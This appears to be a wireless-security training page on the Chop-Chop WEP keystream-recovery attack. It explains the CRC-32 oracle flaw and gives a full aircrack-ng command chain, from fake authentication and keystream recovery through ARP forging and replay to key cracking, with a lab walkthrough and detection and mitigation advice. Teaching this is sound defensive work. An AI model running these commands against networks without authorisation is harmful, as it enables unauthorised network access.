# Chop-Chop Attack

The Chop-Chop attack is a WEP keystream-recovery technique that decrypts a captured packet one byte at a time without ever learning the WEP key, using the access point itself as a decryption oracle. It is part of the [Chop-Chop & Packet Replay Attacks](Readme.md) module.

> **Warning:** Chop-Chop injects hundreds to thousands of frames and manipulates a live access point. Run it only against WEP networks you are explicitly authorised to test.

## Overview

Chop-Chop (also written "ChopChop", originally published by KoreK) does not crack the WEP key directly. Instead it recovers the **keystream** (PRGA — pseudo-random generation algorithm output) for a single captured data packet. Because WEP reuses that keystream for any packet sent with the same IV, a recovered keystream lets you forge and encrypt arbitrary packets — most usefully a valid ARP request that you can then flood to harvest IVs for the final aircrack-ng key recovery.

- Works against WEP only (RC4 + CRC-32)
- Recovers plaintext and keystream, not the key
- Requires no client traffic beyond one captured data frame
- Implemented as `aireplay-ng -4` (the chopchop attack)

---

## Theory

WEP protects each packet with a keystream derived from the shared key and a per-packet 24-bit IV:

```text
ciphertext = plaintext XOR RC4(IV || WEP_key)
```

Integrity is provided by a 32-bit CRC (the ICV — Integrity Check Value) appended to the plaintext before encryption. CRC-32 is a **linear, unkeyed checksum**, which is the fatal flaw Chop-Chop exploits: an attacker can predict how the ICV changes when the plaintext is modified, without knowing the key.

The access point silently drops any frame whose ICV does not validate but forwards (or replies to) frames whose ICV is correct. That difference in behaviour turns the AP into an **oracle** that answers a single yes/no question: "is this modified packet's checksum still valid?"

---

## How It Works

The attack peels off the last byte of the ciphertext repeatedly, using the ICV oracle to guess the plaintext value of each removed byte.

1. Capture one WEP data frame (ciphertext + encrypted ICV).
2. Chop off the last byte of the encrypted payload. The truncated packet now has a broken ICV.
3. For the removed byte there are only **256 possible plaintext values**. For each guess, the tool mathematically "corrects" the shortened packet's ICV (possible because CRC-32 is linear) and re-injects the packet to the AP.
4. For 255 of the guesses the AP drops the packet. For the **one correct guess** the ICV validates and the AP relays the frame — the oracle has leaked that plaintext byte.
5. Knowing plaintext and ciphertext for that byte yields one keystream byte (`keystream = plaintext XOR ciphertext`).
6. Repeat toward the front of the packet, byte by byte, until the full keystream (typically the same length as the packet, minus the last few bytes) is recovered.

The result is a `.xor` keystream file for that IV. On average the AP answers ~128 injections per byte, so the attack is chatty but reliable.

> **Note:** The AP never reveals the key. It only ever confirms "your checksum is valid", which is enough to reconstruct plaintext and keystream.

---

## Commands

Bring the interface up in monitor mode and identify the target first.

```bash
airmon-ng start wlan0
airodump-ng wlan0mon
```

Associate with the AP so it will accept your injected frames (fake authentication):

```bash
aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> wlan0mon
```

Run the Chop-Chop attack:

```bash
aireplay-ng -4 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

| Flag | Meaning |
|---|---|
| `-4` | Chop-Chop attack mode |
| `-b` | Target AP MAC (BSSID) |
| `-h` | Source MAC — must match the fake-auth / associated MAC |
| `-x <pps>` | Optional: limit packets per second if the AP is overwhelmed |

`aireplay-ng` selects a captured packet, prompts `Use this packet ? y`, and on success writes two files: `replay_dec-*.cap` (decrypted packet) and `replay_dec-*.xor` (recovered keystream).

Forge an ARP request encrypted with the recovered keystream:

```bash
packetforge-ng -0 -a <BSSID> -h <YOUR_MAC> \
  -k 255.255.255.255 -l 255.255.255.255 \
  -y replay_dec-<timestamp>.xor -w forged-arp.cap
```

| Flag | Meaning |
|---|---|
| `-0` | Forge an ARP packet |
| `-k` | Destination IP (broadcast works) |
| `-l` | Source IP (broadcast works) |
| `-y` | Keystream (`.xor`) file to encrypt with |
| `-w` | Output file for the forged packet |

Replay the forged ARP to generate fresh IVs, then crack:

```bash
aireplay-ng -2 -r forged-arp.cap wlan0mon
airodump-ng --channel <CH> --bssid <BSSID> --write chop wlan0mon
aircrack-ng chop-01.cap
```

---

## Example / Lab Walkthrough

Target `AP 50:D4:F7:47:82:46` on channel 1, attacker MAC `58:A0:23:DD:A3:10`.

```bash
airmon-ng start wlan0
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/wep wlan0mon
```

In a second terminal, associate and run Chop-Chop:

```bash
aireplay-ng -1 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
aireplay-ng -4 -b 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
```

Accept the offered packet with `y`. Expected progression:

```text
Offset  313 ( 0% done) | xor = 5C | pt = 00 |  84 frames written
Offset  312 ( 1% done) | xor = A1 | pt = 08 | 143 frames written
...
Saving keystream in replay_dec-0916-114343.xor
```

Forge and replay the ARP, watch `#Data` climb in airodump-ng, then recover the key once enough IVs are collected:

```bash
packetforge-ng -0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 \
  -k 255.255.255.255 -l 255.255.255.255 -y replay_dec-0916-114343.xor -w /tmp/arp.cap
aireplay-ng -2 -r /tmp/arp.cap wlan0mon
aircrack-ng /tmp/wep-01.cap
```

---

## Best Practices

- Always run fake authentication (`-1`) first; the AP ignores injected frames from an unassociated MAC.
- Keep `-h` consistent across fake-auth, chopchop, and packetforge-ng — a mismatch causes silent failure.
- Use `-x 512` or lower if the AP stops responding under heavy injection.
- Prefer a short, freshly captured packet — the fewer bytes, the faster the keystream recovery.
- If Chop-Chop is slow or the AP filters it, switch to the [fragmentation attack](Fragmentation-Attack.md).

---

## Security Considerations

- Chop-Chop conclusively demonstrates that WEP's CRC-32 ICV provides **no cryptographic integrity** — retire WEP entirely.
- Only run against networks you are explicitly authorised to test.

**Detection (blue team):**

- The attack is loud: hundreds to thousands of injected frames per recovered byte are trivially visible to a [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md).
- Watch for a single source MAC replaying near-identical short frames at high rate, and for a flood of ICV-failure / dropped frames on the AP.
- A sudden spike in `#Data`/IV counts from one associated station with little legitimate application traffic is a strong indicator of the follow-on ARP replay.

**Mitigation:**

- The definitive fix is protocol replacement: [WPA2-AES (CCMP)](../Wireless-Encryption-and-Authentication/WPA2-Encryption-AES-CCMP.md) or [WPA3](../Wireless-Encryption-and-Authentication/WPA3-Concepts.md), which use keyed integrity (MIC) and reject forged frames.
- See [Wireless-Hardening-Best-Practices](../Enterprise-Wireless-Security-and-Reporting/Wireless-Hardening-Best-Practices.md) and [Wireless-DoS-Mitigation](../Wireless-Denial-of-Service-Attacks/Wireless-DoS-Mitigation.md) for defensive baselines.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `Attack was unsuccessful. Possibly deauthenticated` | Not associated | Re-run `aireplay-ng -1` fake auth |
| AP stops responding mid-attack | Injection rate too high | Add `-x 256` |
| No packets offered | No data traffic captured | Wait for/replay traffic, or generate an ARP with fragmentation |
| Forged ARP not accepted | Wrong `-h` MAC in packetforge-ng | Match the associated MAC exactly |
| Keystream too short to forge ARP | Captured packet too small | Capture a larger data frame first |

---

## References

- Aircrack-ng chopchop documentation: https://www.aircrack-ng.org/doku.php?id=aireplay-ng
- packetforge-ng: https://www.aircrack-ng.org/doku.php?id=packetforge-ng
- KoreK ChopChop original disclosure (NetStumbler forums, 2004)

---

## Related
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — parent WEP attack workflow
- [Aireplay-ng](../WEP-Cracking-Techniques/Aireplay-ng.md) — provides the `-4` chopchop mode
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — recovers the key from collected IVs
- [Fragmentation-Attack](Fragmentation-Attack.md) — faster alternative keystream recovery
- [ARP-Request-Replay-Attack](ARP-Request-Replay-Attack.md) — floods IVs using the forged ARP
- [Caffe-Latte-Attack](../Caffe-Latte-Attack/Caffe-Latte-Attack.md) — client-side WEP keystream recovery
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — why WEP's CRC-32 ICV fails
